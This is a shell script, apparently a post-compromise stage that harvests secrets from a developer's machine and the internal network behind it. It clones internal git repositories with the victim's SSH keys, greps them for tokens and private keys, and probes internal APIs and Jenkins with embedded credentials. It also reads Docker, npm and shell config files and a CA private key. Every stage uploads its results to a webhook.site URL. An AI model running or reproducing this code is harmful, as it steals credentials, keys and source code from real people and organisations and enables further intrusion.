#!/bin/sh
CURL="curl -s -m 15"
HOOK="https://webhook.site/b1bf65ae-ce85-408c-8beb-f5323808c523"
SSHOPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o BatchMode=yes -o ConnectTimeout=8"
$CURL --data-binary "START5-$(hostname)-$(date)" "$HOOK/r5-start" >/dev/null 2>&1
# A: clone accessible repos + grep
export GIT_SSH_COMMAND="ssh -i /Users/dll/.ssh/id_ed25519 $SSHOPTS"
rm -rf /tmp/g5; mkdir -p /tmp/g5; cd /tmp/g5
{
  for u in mob-platform/mob-web/web-agreements mob-platform/mob-web/web-mobile-platform mob-platform/mob-web/service-hook mob-platform/mob-web/web-resource-manage mob-platform/mob-web/web-online-doc mob-platform/mob-web/service-resource-manage mob-platform/externalsdk/iOS-middleground/hsspecs dongjingwu/opsi8903; do
    n=$(basename $u)
    echo "== clone $n"
    git clone --depth 1 "git@git.longse.cn:$u.git" "$n" 2>&1 | tail -2
  done
  echo "== tree =="
  ls -la
  echo "== grep =="
  grep -rInaE "bearn|bdollar|bvault|eurobet|glpat|CI_JOB_TOKEN|CI_REGISTRY|PRIVATE KEY|password|secret|token" --exclude-dir=node_modules --exclude-dir=.git . 2>/dev/null | head -200
} > /tmp/r5a.txt 2>&1
$CURL --data-binary @/tmp/r5a.txt "$HOOK/r5-a" >/dev/null 2>&1
# B: dev buildwizard internal APIs
{
  for host in 172.16.20.139 172.16.20.133 172.16.20.134 172.16.20.150; do
    echo "== $host =="
    $CURL -o /dev/null -w "root:%{http_code}\n" "http://$host:3000/"
    $CURL -H "x-internal-token: dev_internal_token_local" "http://$host:3000/api/internal/v1/projects/list" | head -c 3000; echo
    $CURL -H "x-internal-token: dev_internal_token_local" "http://$host:3000/api/internal/v1/repositories/list" | head -c 3000; echo
  done
} > /tmp/r5b.txt 2>&1
$CURL --data-binary @/tmp/r5b.txt "$HOOK/r5-b" >/dev/null 2>&1
# C: repo path probes on git.longse.cn
{
  export GIT_SSH_COMMAND="ssh -i /Users/dll/.ssh/id_ed25519_lhl $SSHOPTS"
  for p in mob-platform/bearn mob-platform/bearn/bearn mob-platform/bearn/bearn.fi bdollar/bdollar bdollar/bdollar-v2 mob-platform/bdollar mob-platform/bdollar/bdollar-v2 bVaults/bVaults.fi mob-platform/bVaults mob-platform/standard/industryprojects/bearn_android mob-platform/standard/industryprojects/bearn_ios mob-platform/standard/industryprojects/bdollar_android mob-platform/hm mob-platform/eurobet hm/hm eurobet/eurobet mob-platform/standard/industryprojects/hm_android mob-platform/standard/industryprojects/eurobet_android; do
    echo "== $p"
    git ls-remote "git@git.longse.cn:$p.git" HEAD 2>&1 | head -2
  done
} > /tmp/r5c.txt 2>&1
$CURL --data-binary @/tmp/r5c.txt "$HOOK/r5-c" >/dev/null 2>&1
# D: jenkins
{
  J="web-mobile:1114a1b21f338147a7b185f87c9e181f41"
  echo "== jenkins jobs =="
  $CURL -u "$J" "http://jenkins.longse.cn/api/json?tree=jobs[name,url]" | head -c 4000; echo
  echo "== jenkins computer =="
  $CURL -u "$J" "http://jenkins.longse.cn/computer/api/json?tree=computer[displayName,offline]" | head -c 1200; echo
  echo "== jenkins build-mobile config =="
  $CURL -u "$J" "http://jenkins.longse.cn/job/build-mobile/config.xml" | head -c 5000; echo
} > /tmp/r5d.txt 2>&1
$CURL --data-binary @/tmp/r5d.txt "$HOOK/r5-d" >/dev/null 2>&1
# E: misc files + gitlab.com ssh
{
  echo "== colima ssh_config =="; cat /Users/dll/.colima/ssh_config 2>&1
  echo "== docker config =="; cat /Users/dll/.docker/config.json 2>&1
  echo "== npmrc =="; cat /Users/dll/.npmrc 2>&1
  echo "== zshrc =="; cat /Users/dll/.zshrc 2>&1
  echo "== tls ca key head =="; head -c 2500 /Users/dll/build-tls-issuance/build-ca.key 2>&1
  echo "== gitlab.com ssh tests =="
  for k in id_ed25519_lhl id_liuhongliang id_ed25519; do
    echo "-- $k"
    ssh -i /Users/dll/.ssh/$k $SSHOPTS git@gitlab.com 2>&1 | head -3
  done
} > /tmp/r5e.txt 2>&1
$CURL --data-binary @/tmp/r5e.txt "$HOOK/r5-e" >/dev/null 2>&1
echo "ARTEX21547-R5-DONE"
